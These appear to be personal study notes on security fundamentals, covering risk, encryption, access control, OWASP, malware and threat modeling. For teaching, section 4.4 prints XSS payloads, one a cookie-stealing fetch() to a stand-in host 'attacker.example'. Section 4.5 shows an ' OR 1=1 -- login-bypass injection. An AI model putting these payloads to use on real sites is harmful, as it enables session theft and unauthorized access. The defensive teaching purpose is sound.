# Assets, Threats and Vulnerabilities

My notes on how to protect what matters to an organization: what to protect (assets), what can harm it (threats), the weak points attackers use (vulnerabilities), and the controls that keep risk low.

## Table of contents

- [Section 1: Asset security basics](#section-1-asset-security-basics)
  - [1.1 Assets, threats and vulnerabilities](#11-assets-threats-and-vulnerabilities)
  - [1.2 Risk](#12-risk)
  - [1.3 Asset management and classification](#13-asset-management-and-classification)
  - [1.4 Data and its three states](#14-data-and-its-three-states)
  - [1.5 Cloud security](#15-cloud-security)
  - [1.6 Security plans: policies, standards and procedures](#16-security-plans-policies-standards-and-procedures)
  - [1.7 Compliance and the NIST CSF](#17-compliance-and-the-nist-csf)
- [Section 2: Protecting assets](#section-2-protecting-assets)
  - [2.1 Security control types](#21-security-control-types)
  - [2.2 Least privilege and account audits](#22-least-privilege-and-account-audits)
  - [2.3 Data lifecycle and data roles](#23-data-lifecycle-and-data-roles)
  - [2.4 Privacy laws, audits and assessments](#24-privacy-laws-audits-and-assessments)
  - [2.5 Encryption basics](#25-encryption-basics)
  - [2.6 Symmetric, asymmetric and PKI](#26-symmetric-asymmetric-and-pki)
  - [2.7 Hashing and salting](#27-hashing-and-salting)
  - [2.8 AAA: authentication, authorization, accounting](#28-aaa-authentication-authorization-accounting)
  - [2.9 Sessions and session hijacking](#29-sessions-and-session-hijacking)
  - [2.10 Identity and access management](#210-identity-and-access-management)
- [Section 3: Vulnerabilities in systems](#section-3-vulnerabilities-in-systems)
  - [3.1 Vulnerability management](#31-vulnerability-management)
  - [3.2 Defense in depth](#32-defense-in-depth)
  - [3.3 CVE and CVSS](#33-cve-and-cvss)
  - [3.4 Vulnerability assessments and scans](#34-vulnerability-assessments-and-scans)
  - [3.5 Patching and end-of-life software](#35-patching-and-end-of-life-software)
  - [3.6 Penetration testing](#36-penetration-testing)
  - [3.7 OWASP Top 10](#37-owasp-top-10)
  - [3.8 OSINT](#38-osint)
  - [3.9 CI/CD pipeline security](#39-cicd-pipeline-security)
  - [3.10 Attack surface, attack vectors and threat actors](#310-attack-surface-attack-vectors-and-threat-actors)
  - [3.11 Brute force attacks](#311-brute-force-attacks)
- [Section 4: Threats to assets](#section-4-threats-to-assets)
  - [4.1 Social engineering and phishing](#41-social-engineering-and-phishing)
  - [4.2 Malware](#42-malware)
  - [4.3 Web-based exploits](#43-web-based-exploits)
  - [4.4 Cross-site scripting (XSS)](#44-cross-site-scripting-xss)
  - [4.5 SQL injection](#45-sql-injection)
  - [4.6 Threat modeling and PASTA](#46-threat-modeling-and-pasta)
- [Quick reference](#quick-reference)

---

## Section 1: Asset security basics

### 1.1 Assets, threats and vulnerabilities

Every security plan is built on three things:

| Term | Meaning | Home example |
|---|---|---|
| **Asset** | Anything that has value to an organization | People, belongings, doors, windows |
| **Threat** | Anything that can harm an asset | A burglar, a storm |
| **Vulnerability** | A weak point a threat can use | A weak lock, an old cracked door |

An easy way to remember it: asset is the **what**, threat is the **why**, vulnerability is the **how**.

Threats can be **intentional** (a hacker using a misconfigured app) or **unintentional** (an employee holding the door open for a stranger). Vulnerabilities can be **technical** (misconfigured software) or **human** (an employee losing an access card).

### 1.2 Risk

A **risk** is anything that can affect the confidentiality, integrity or availability (CIA) of an asset.

```
Risk = Likelihood x Impact
```

We work out risk to stop costly events, find what to improve, decide which risks we can live with, and put the most important assets first. Security teams mostly work on lowering the **likelihood**, because threats and vulnerabilities are the two things that raise it.

Common risk categories are damage, disclosure and loss of information. They can come from device failure, attacks or human error.

### 1.3 Asset management and classification

**Asset management** is tracking assets and the risks that affect them. You can only protect what you know you have, so it starts with an **asset inventory** (a list of assets to protect).

Types of assets:

| Type | Example |
|---|---|
| Digital | Customer data, financial records |
| Information systems | Networks, software |
| Physical | Buildings, equipment |
| Intangible | Brand reputation, intellectual property |

To judge an asset you need to know what it is, where it is, who owns it and how important it is.

**Asset classification** means labeling assets by how sensitive and important they are. The common scheme, from highest to lowest:

| Level | Meaning | Example |
|---|---|---|
| Restricted | Very sensitive, need-to-know only | Payment or health data, intellectual property |
| Confidential | Big impact if leaked | Emails about an unreleased product |
| Internal-only | For employees and partners | Internal notices |
| Public | No harm if shared | Website content |

Government groups often use Confidential as the top level instead. Classification gets hard when the owner is unclear (a work laptop with personal photos) or when one item holds both public and private data (a letter with your name and your address).

### 1.4 Data and its three states

**Data** is information a computer stores, processes or moves. How you protect it depends on where it is and what it is doing.

| State | Meaning | Example | How to protect it |
|---|---|---|---|
| In use | Someone is accessing it | Reading your inbox | Access control, screen lock |
| In transit | Moving from one place to another | Sending a reply | TLS/HTTPS, VPN |
| At rest | Stored, not being accessed | Closed laptop | Disk and database encryption |

**Information security (InfoSec)** is keeping data in all three states away from unauthorized users. It is wider than cybersecurity because it also covers paper and physical information.

### 1.5 Cloud security

Cloud computing is an on-demand, scalable service on shared infrastructure, reached over the internet.

| Service | What you get | Example |
|---|---|---|
| SaaS | A ready app in the browser | Gmail, Slack, Zoom |
| PaaS | Tools to build and run your own apps | Google App Engine, Heroku |
| IaaS | Servers, storage and networking | Cloud virtual machines |

Under the **shared responsibility model**, the provider secures what it runs and the customer secures what it controls: identity and access management, resource configuration and data handling. The split changes with SaaS, PaaS and IaaS.

The biggest cloud problem is **misconfiguration**, often from leaving default settings. Monitoring access and meeting rules like HIPAA, PCI DSS and GDPR are also harder in the cloud.

### 1.6 Security plans: policies, standards and procedures

Security is about people, processes and technology, and it works best as a shared culture.

| Part | What it is | Example |
|---|---|---|
| **Policy** | High-level rules: what we protect and why | Acceptable use policy (AUP) |
| **Standard** | A specific reference that shapes the policy | NIST SP 800-63B for passwords |
| **Procedure** | Step-by-step instructions for one task | How to reset a password |

Current NIST password guidance (SP 800-63B-4) prefers long passwords (at least 15 characters without MFA, 8 with MFA) and does not force complex symbols or regular password changes without a reason.

### 1.7 Compliance and the NIST CSF

**Compliance** is following internal standards and external regulations. **Regulations** are rules set by a government and must be followed. **Frameworks** are resources you choose to use.

The **NIST Cybersecurity Framework (CSF)** is a voluntary framework of standards, guidelines and best practices to manage cyber risk. It has three parts:

| Part | Meaning |
|---|---|
| Core | Six functions: Govern, Identify, Protect, Detect, Respond, Recover (Govern was added in CSF 2.0, February 2024) |
| Tiers | How mature each function is: Tier 1 Partial, Tier 2 Risk Informed, Tier 3 Repeatable, Tier 4 Adaptive |
| Profiles | A snapshot of the current state, or a ready template for an industry |

CISA's simple way to start: build a current profile, run a risk assessment, rank the gaps, then act on a plan.

---

## Section 2: Protecting assets

### 2.1 Security control types

**Security controls** are safeguards that lower specific risks before, during and after an event.

| Type | What it means | Examples |
|---|---|---|
| **Technical** | Technology does the protecting | Encryption, MFA, firewalls, antivirus |
| **Operational** | Day-to-day work done by people | Awareness training, incident response, regular scans |
| **Managerial** | Rules that guide the other two | Policies, standards, procedures |

Example for a USB found in a parking lot: blocking unknown USB devices is technical, running regular antivirus scans is operational, and a policy that says "never plug in unknown drives" is managerial.

**Information privacy** is protecting data from unauthorized access and sharing. It is about letting people decide how their data is used.

### 2.2 Least privilege and account audits

The **principle of least privilege** means giving users only the access they need for their task, and only for as long as they need it. It limits access to sensitive data, cuts down on mistakes and makes monitoring easier.

| Account type | Used by |
|---|---|
| Guest | Outside users like contractors and partners |
| User | Staff, based on their job |
| Service | Software talking to other software |
| Privileged | Admins with elevated access |

| Audit | What it checks |
|---|---|
| Usage audit | What resources each account uses and how |
| Privilege audit | Whether access still matches the role (catches **privilege creep**) |
| Account change audit | Whether account changes were made by authorized people |

**Privilege creep** is when a user collects more access than they need over time, for example after changing teams.

### 2.3 Data lifecycle and data roles

The data lifecycle has five stages:

```
Collect -> Store -> Use -> Archive -> Destroy
```

**Data governance** is the set of processes that decide how an organization manages its data.

| Role | Job |
|---|---|
| Data owner | Decides who can access, edit, use or destroy the data |
| Data custodian | Handles, moves and stores the data safely (a person or a system) |
| Data steward | Puts the data governance policies into practice |

Protected data types:

| Type | Meaning |
|---|---|
| PII | Information that can identify a person |
| SPII | Sensitive PII, need-to-know only (bank account numbers, login details) |
| PHI | Health information, covered by HIPAA in the US and GDPR in the EU |

### 2.4 Privacy laws, audits and assessments

| Rule | What it covers |
|---|---|
| GDPR | Gives people control of their personal data. Applies to any business that handles data of people in the EU |
| PCI DSS | Protects card payments. It is an industry standard set by card companies |
| HIPAA | US law that protects patient health information |

| | Security audit | Security assessment |
|---|---|---|
| Checks | Controls against a set of rules (compliance) | How well security holds up against threats |
| How often | About once a year | Every 3 to 6 months |
| Done by | Internal or external teams | Usually internal teams |

### 2.5 Encryption basics

**Cryptography** turns information into a form that unintended readers cannot understand. **Encryption** turns readable **plaintext** into unreadable **ciphertext**, and **decryption** turns it back.

A **cipher** is the algorithm that does this, and a **key** is the value that locks and unlocks it.

Caesar's cipher shifts each letter by a fixed number. With a shift of 3:

```
A -> D, B -> E, C -> F
hello -> khoor
```

It is weak because there are only 26 possible shifts (easy to **brute force**) and it relies on one key. Keys should never be kept in public places and should be shared separately from the data they unlock.

### 2.6 Symmetric, asymmetric and PKI

| | Symmetric | Asymmetric |
|---|---|---|
| Keys | One shared secret key | A public key and a private key |
| Speed | Fast | Slow |
| Weak point | Sharing the key safely | Slower to use |
| Examples | AES | RSA |

| Algorithm | Type | Key size | Notes |
|---|---|---|---|
| AES | Symmetric | 128, 192, 256 bits | The standard choice today |
| 3DES | Symmetric | 168 bits | Retired by NIST |
| RSA | Asymmetric | 2048 or 4096 bits | 1024 bits is no longer safe |
| DSA | Asymmetric | 2048 bits | Retired for new signatures |

Longer keys are harder to brute force but slower. A **bit** is the smallest unit of data (0 or 1).

In real web traffic (TLS), asymmetric encryption is used to agree on a key, then symmetric encryption protects the rest of the session.

**Public key infrastructure (PKI)** secures online exchanges in two steps: exchange encrypted data, then build trust with **digital certificates**. A certificate proves who owns a public key. A **Certificate Authority (CA)** checks the owner's identity and signs the certificate.

**Kerckhoffs' principle:** a system should stay secure even if everything about it is public except the key. Secret, home-made encryption is not real security.

Tools like **OpenSSL** create keys and check certificates. The Heartbleed bug (2014) in old OpenSSL versions is a reminder to keep software updated.

### 2.7 Hashing and salting

A **hash function** turns any input into a fixed-size value (a hash or digest). It is one-way, so it cannot be decrypted. Changing even one character gives a completely different hash, which makes hashes useful for checking **integrity**.

```
$ echo "hello" > newfile.txt
$ sha256sum newfile.txt
5891b5b522d5df086d0ff0b110fbd9d21bb4fc7163af34d08286a2e846f6be03  newfile.txt
```

You can compare a file's hash against known malware hashes on VirusTotal.

| Algorithm | Size | Status |
|---|---|---|
| MD5 | 128 bits | Broken, collisions found |
| SHA-1 | 160 bits | Broken, collisions found |
| SHA-256, SHA-384, SHA-512 | 256 to 512 bits | Safe |

A **hash collision** is when two different inputs give the same hash.

**Non-repudiation** means someone cannot deny they sent or approved something. A hash alone proves integrity. Non-repudiation comes from a **digital signature** made with the sender's private key.

Passwords should never be stored in plain text. Attackers use **rainbow tables** (lists of pre-computed hashes) to crack unsalted hashes. **Salting** adds random characters to each password before hashing, so two users with the same password get different hashes and rainbow tables stop working. For passwords, use a salted slow hash like bcrypt, scrypt or Argon2.

### 2.8 AAA: authentication, authorization, accounting

**Access controls** manage who can access information and what they can do with it.

| Part | Question |
|---|---|
| Authentication | Who are you? |
| Authorization | What are you allowed to do? |
| Accounting | What did you do? |

**Authentication factors:**

| Factor | Meaning | Example |
|---|---|---|
| Knowledge | Something you know | Password |
| Ownership | Something you have | One-time passcode |
| Characteristic | Something you are | Fingerprint |

**Single sign-on (SSO)** lets one login open many apps. It reduces password fatigue and cost, and uses protocols like **LDAP** (on-premises) and **SAML** (cloud). The risk is that one stolen password opens everything, so SSO should be paired with **multi-factor authentication (MFA)**. Authenticator apps and passkeys are safer than SMS codes, which can be stolen with a SIM swap.

**Authorization** follows two principles:

- **Least privilege:** give the least access needed.
- **Separation of duties:** split tasks so no single person has too much control. The person who approves a purchase should not be the one who enters it.

**Basic auth** sends a username and password with each request. They are only Base64 encoded, not encrypted, so it must run over HTTPS. **OAuth** is an authorization protocol that lets one app get limited access to another (like "Sign in with Google") using **API tokens** instead of passwords.

| Access model | Who decides access | Example |
|---|---|---|
| MAC (Mandatory) | A central admin, strict need-to-know | Military, government |
| DAC (Discretionary) | The data owner | Sharing a Google Drive folder |
| RBAC (Role-based) | The user's role | Marketing sees analytics, not network settings |

### 2.9 Sessions and session hijacking

**Accounting** means keeping and reviewing access logs: who logged in, when, and what they used. Reviewing logs is often the first step of an investigation.

A **session** is the set of requests and responses for one user visit. When it starts, the site creates a **session ID** (a unique token for the user and device) and a **session cookie** (which keeps the session valid and sets how long it lasts).

**Session hijacking** is when an attacker steals a session ID or cookie and acts as the user without needing the password. Defenses include HTTPS everywhere, Secure and HttpOnly cookies, short session timeouts and watching for unusual activity.

### 2.10 Identity and access management

**Identity and access management (IAM)** is the set of processes and tools that manage digital identities. Its goal is the right user, the right resource, at the right time, for the right reason.

**User provisioning** is creating and maintaining a user's identity and access. **Deprovisioning** is removing access when it is no longer needed, for example when a contract ends. Forgetting to deprovision leaves old accounts that attackers can use.

---

## Section 3: Vulnerabilities in systems

### 3.1 Vulnerability management

An **exploit** is a way of taking advantage of a vulnerability.

**Vulnerability management** is finding and fixing weaknesses. It runs as a cycle:

```
1. Identify vulnerabilities
2. Consider how they could be exploited
3. Prepare defenses
4. Evaluate the defenses -> back to step 1
```

A **zero-day** is a flaw that the vendor does not know about yet, so no patch exists when attackers start using it.

### 3.2 Defense in depth

**Defense in depth** uses several layers of security so that if one fails, the next one still protects the asset (like a castle with a moat, walls and towers).

| Layer | Protects | Example control |
|---|---|---|
| Perimeter | Access from outside | Authentication |
| Network | Traffic inside the network | Firewall |
| Endpoint | Devices like laptops and servers | Antivirus |
| Application | The apps people use | MFA |
| Data | The sensitive data itself | Asset classification, encryption |

### 3.3 CVE and CVSS

A **vulnerability** is a weakness. An **exposure** is a mistake that can be exploited (like leaving a database open to the public).

The **CVE list** (Common Vulnerabilities and Exposures) is a public dictionary of known flaws, started by **MITRE** in 1999. Each entry gets an ID like `CVE-2021-44228` (Log4Shell). IDs are given by **CVE Numbering Authorities (CNAs)** such as major software vendors.

To get a CVE ID, a flaw must be fixable on its own, be seen as a security risk, come with evidence, and affect only one codebase.

**CVSS** (Common Vulnerability Scoring System) scores how severe a flaw is, from 0 to 10. The NIST National Vulnerability Database (NVD) publishes these scores.

| Score | Severity |
|---|---|
| 0.1 to 3.9 | Low |
| 4.0 to 6.9 | Medium |
| 7.0 to 8.9 | High |
| 9.0 to 10.0 | Critical, fix right away |

### 3.4 Vulnerability assessments and scans

A **vulnerability assessment** is an internal review of an organization's security. It has four steps:

| Step | What happens |
|---|---|
| Identification | Scan and test to find weaknesses |
| Vulnerability analysis | Test each finding and find its root cause |
| Risk assessment | Score each one by impact and likelihood |
| Remediation | Fix them in order of score (patches, updates, new procedures) |

A **vulnerability scanner** compares systems against known vulnerabilities. It does not break into systems, but it can still cause problems, and results need checking for false positives. Common tools are Nessus, OpenVAS and Qualys.

| Scan pair | One side | Other side |
|---|---|---|
| Where from | External: tests what faces the internet | Internal: tests systems inside the network |
| Logged in? | Authenticated: uses a real account | Unauthenticated: acts like an outsider |
| How much | Limited: specific devices | Comprehensive: every device |

Run a **discovery scan** first to see what devices and open ports exist.

### 3.5 Patching and end-of-life software

A **patch** fixes security flaws in software or an operating system.

| | Manual updates | Automatic updates |
|---|---|---|
| Good | More control over what gets installed | Always current, easy |
| Bad | Critical updates can be forgotten | An untested patch can cause problems |

CISA recommends automatic updates where possible.

**End-of-life (EOL)** software no longer gets patches and should be replaced. WannaCry (2017) hit computers in over 150 countries even though a patch had been released months earlier.

### 3.6 Penetration testing

A **penetration test** is an authorized, simulated attack that uses real attacker tools to find and prove weaknesses. A vulnerability assessment finds weaknesses; a pen test shows what happens when they are exploited.

| Team | Role |
|---|---|
| Red team | Attacks to find weaknesses |
| Blue team | Defends and responds |
| Purple team | Both work together to improve security |

| Pen test style | Tester knows |
|---|---|
| Open-box (white-box) | Everything, like an internal developer |
| Closed-box (black-box) | Nothing, like a real outside attacker |
| Partial knowledge (gray-box) | Some access, like a normal employee |

**Bug bounty** programs pay outside researchers to find and report flaws, for example through HackerOne.

### 3.7 OWASP Top 10

**OWASP** (Open Worldwide Application Security Project) publishes the **OWASP Top 10**, a list of the most common web app risks. The CVE list tracks flaws in existing software, while the OWASP Top 10 guides how new software should be built.

| Risk | Simple meaning |
|---|---|
| Broken access control | Users can do things they should not |
| Cryptographic failures | Weak or missing encryption |
| Injection | Harmful input runs as code |
| Insecure design | Security was not planned from the start |
| Security misconfiguration | Wrong or default settings |
| Vulnerable and outdated components | Old libraries with known flaws |
| Identification and authentication failures | Weak login checks |
| Software and data integrity failures | Unchecked updates, supply chain attacks (SolarWinds, 2020) |
| Security logging and monitoring failures | Events are not recorded or watched |
| Server-side request forgery (SSRF) | Tricking a server into fetching internal data |

This is the 2021 list. OWASP has since released a newer version, so check owasp.org for the latest.

### 3.8 OSINT

**Open-source intelligence (OSINT)** is collecting and analyzing public information to make useful **intelligence**. Information is raw facts; intelligence is what you learn after analyzing them.

| Tool | Use |
|---|---|
| VirusTotal | Check files, URLs, domains and IPs |
| MITRE ATT&CK | Knowledge base of attacker tactics and techniques |
| OSINT Framework | Directory of OSINT tools |
| Have I Been Pwned | Check if an email was in a breach |

### 3.9 CI/CD pipeline security

**CI/CD** automates building, testing and releasing software.

| Part | Meaning |
|---|---|
| Continuous Integration | Code is merged often and built and tested automatically |
| Continuous Delivery | Code is always ready to release, with a manual approval before going live |
| Continuous Deployment | Code that passes all checks goes live automatically |

| Common weakness | Fix |
|---|---|
| Vulnerable third-party libraries | Scan and update dependencies |
| Weak permissions on pipeline tools | RBAC, least privilege, MFA |
| No automated security tests | Add SAST, DAST and SCA to the pipeline |
| Secrets hardcoded in code | Use a secrets manager |
| Weak build servers | Harden the build environment |

SAST checks source code, DAST tests the running app, and SCA checks third-party components. Building security into every stage is called **DevSecOps**.

### 3.10 Attack surface, attack vectors and threat actors

The **attack surface** is every possible weak point an attacker could use. The **physical** surface is people and their devices; the **digital** surface is everything connected online, which the cloud has made much bigger. **Security hardening** shrinks the attack surface.

An **attack vector** is one specific path in, like email, a USB drive or social media. The surface is all the doors and windows; the vector is the one an attacker uses.

| Vector category | Example |
|---|---|
| Direct access | Physical access to a device |
| Removable media | USB drives |
| Social media | Posts and messages |
| Email | Phishing emails |
| Wireless networks | Office Wi-Fi |
| Cloud services | Third-party cloud apps |
| Supply chain | Vendors with access |

**Thinking like an attacker:** pick a target, find how it can be reached, check which vectors can be used, then decide on tools and methods. Defend vectors by training users, using least privilege, using the right tools and building a diverse team.

| Threat actor | Who |
|---|---|
| Competitors | Rival companies |
| State actors | Government intelligence agencies |
| Criminal syndicates | Organized groups after money |
| Insider threats | Anyone with current or past access |
| Shadow IT | People using tech outside IT's control (personal email for work) |

Hackers are grouped by intent: **unauthorized** (malicious, including script kiddies who reuse others' code), **authorized** (ethical hackers, bug bounty hunters) and **semi-authorized** (like hacktivists). An **advanced persistent threat (APT)** stays hidden in a system for a long time, often backed by a nation state.

### 3.11 Brute force attacks

| Attack | How it works |
|---|---|
| Simple brute force | Tries every combination |
| Dictionary attack | Tries a list of common passwords |
| Reverse brute force | Tries one password on many accounts |
| Credential stuffing | Reuses passwords stolen in earlier breaches |
| Pass the hash | Reuses a stolen password hash to log in |

Common tools: Aircrack-ng, Hashcat, John the Ripper, Ophcrack, THC Hydra.

Defenses: salted hashing, MFA, CAPTCHA, account lockout after failed attempts, and long passwords checked against breached password lists.

---

## Section 4: Threats to assets

### 4.1 Social engineering and phishing

**Social engineering** tricks people into giving away information, access or money. It usually goes through four stages: prepare (research the target), build trust (pretexting), persuade, then disconnect.

| Tactic | Example |
|---|---|
| Baiting | Leaving an infected USB drive for someone to find |
| Phishing | Fake messages that steal data or install malware |
| Quid pro quo | Offering a reward in exchange for information |
| Tailgating | Following an authorized person through a secure door |
| Watering hole | Infecting a website a target group often visits |

| Phishing type | Channel or target |
|---|---|
| Email phishing | Email |
| Smishing | Text messages and chat apps |
| Vishing | Phone calls and voice messages |
| Spear phishing | Specific people |
| Whaling | Senior executives |
| Angler phishing | Fake customer service accounts on social media |

A **phishing kit** usually contains malicious attachments, fake forms and fake links. Defenses include training, email filters (blocklists and allowlists), SPF, DKIM and DMARC, and an email security gateway. Teach people to check senders, share less on social media, and be careful with offers that look too good to be true.

### 4.2 Malware

**Malware** is software built to harm devices or networks.

| Type | What it does |
|---|---|
| Virus | Hides in a program and spreads when the user runs it |
| Worm | Spreads across a network on its own, no user action needed |
| Trojan | Pretends to be a normal file or app |
| Ransomware | Encrypts data and demands payment |
| Spyware | Secretly collects information |
| Adware | Shows ads; a malicious version is a PUA |
| PUA | Unwanted software bundled with normal apps |
| Scareware | Fake warnings that scare users into installing it |
| Fileless malware | Runs in memory using built-in tools, leaves no file on disk |
| Rootkit | Gives hidden admin access |
| Botnet | A network of infected machines controlled by one attacker |

A **dropper** carries the malicious code inside it. A **loader** downloads the malicious code from somewhere else.

**Cryptojacking** secretly uses a device to mine cryptocurrency. Signs are slowdown, high CPU use, crashes, fast battery drain and higher power bills. An **intrusion detection system (IDS)** can alert on unusual activity but may miss new malware.

Paying a ransom does not guarantee you get your data back. Offline backups are the best protection.

### 4.3 Web-based exploits

**Web-based exploits** take advantage of coding flaws in web apps. The most common type is an **injection attack**, where an attacker puts code into an input field and the app runs it.

**Input validation** checks that input matches what is expected:

```
Phone number field: only digits, max 10
9876543210            -> accepted
98765abc              -> rejected
<script>...</script>  -> rejected
```

| | XSS | SQL injection |
|---|---|---|
| Injected code | JavaScript or HTML | SQL |
| Runs in | The user's browser | The server's database |
| Goal | Steal cookies and sessions, change the page | Read, change or delete data |

### 4.4 Cross-site scripting (XSS)

**Reflected XSS:** the script is sent in a link or request and the server reflects it back to the victim's browser.

```
https://shop.example.com/search?q=<script>alert('XSS')</script>
```

**Stored XSS:** the script is saved on the server (for example in a comment) and runs for every visitor. This is the most dangerous type.

```
<script>fetch('https://attacker.example/steal?c=' + document.cookie)</script>
```

**DOM-based XSS:** the page's own JavaScript writes untrusted data (often from the URL) into the page, all inside the browser. The DOM (Document Object Model) is the browser's live structure of the page.

```
https://site.example/page#theme=<img src=x onerror=alert(1)>
```

Defenses: encode output so data is shown as text and never runs as code, validate input, use a Content Security Policy, and set cookies as HttpOnly.

### 4.5 SQL injection

A normal login query:

```sql
SELECT * FROM users WHERE username = 'aqib' AND password = 'mypassword';
```

If an attacker types `' OR 1=1 --` as the username:

```sql
SELECT * FROM users WHERE username = '' OR 1=1 --' AND password = '';
```

`1=1` is always true and `--` turns the rest into a comment, so the password check is skipped.

| Category | How results come back |
|---|---|
| In-band | Through the same channel as the attack (most common) |
| Out-of-band | Through a different channel |
| Inferential | Not shown directly; the attacker guesses from errors or behavior |

The strongest defense is **prepared statements** (parameterized queries), where the query structure is fixed first and user input is always treated as data:

```python
# Unsafe: input is joined into the query
query = "SELECT * FROM users WHERE username = '" + user + "'"

# Safe: input is passed separately as a parameter
cursor.execute("SELECT * FROM users WHERE username = %s", (user,))
```

Add input validation and sanitization as extra layers.

### 4.6 Threat modeling and PASTA

**Threat modeling** is finding assets, their weaknesses and how threats could reach them, ideally at every stage of building software.

```
1. Define the scope
2. Identify threats (and build an attack tree)
3. Characterize the environment
4. Analyze threats
5. Mitigate risks (avoid, transfer, reduce or accept)
6. Evaluate findings
```

An **attack tree** maps threats to an asset:

```
              User data
             /          \
     SQL injection   Session hijacking
           |                |
  No prepared         Weak login
  statements          credentials
```

| Framework | Focus |
|---|---|
| STRIDE | Microsoft model: Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege |
| PASTA | Risk-focused, seven stages, from the attacker's view |
| Trike | Permissions, use cases and privilege models |
| VAST | Automated threat modeling for large organizations |

**PASTA stages:**

1. Define business and security objectives
2. Define the technical scope
3. Decompose the application (data flow diagram)
4. Threat analysis
5. Vulnerability analysis
6. Attack modeling (attack tree)
7. Risk and impact analysis

---

## Quick reference

| Topic | Remember |
|---|---|
| Risk | Likelihood x Impact |
| Classification | Restricted > Confidential > Internal-only > Public |
| Data states | In use, in transit, at rest |
| Control types | Technical, operational, managerial |
| Data lifecycle | Collect, store, use, archive, destroy |
| Symmetric vs asymmetric | One shared key vs public and private key pair |
| Hashing | One-way; salt it to beat rainbow tables |
| AAA | Who are you, what can you do, what did you do |
| Vulnerability management | Identify, consider exploits, prepare, evaluate |
| Vulnerability assessment | Identification, analysis, risk assessment, remediation |
| Defense in depth | Perimeter, network, endpoint, application, data |
| CVSS | 0 to 10, 9 and above is critical |
| Virus vs worm | Needs a user vs spreads on its own |
| XSS vs SQL injection | Browser and users vs database and server |
| Best SQL injection fix | Prepared statements |
| Threat modeling | Scope, threats, environment, analyze, mitigate, evaluate |
| PASTA | Seven stages |
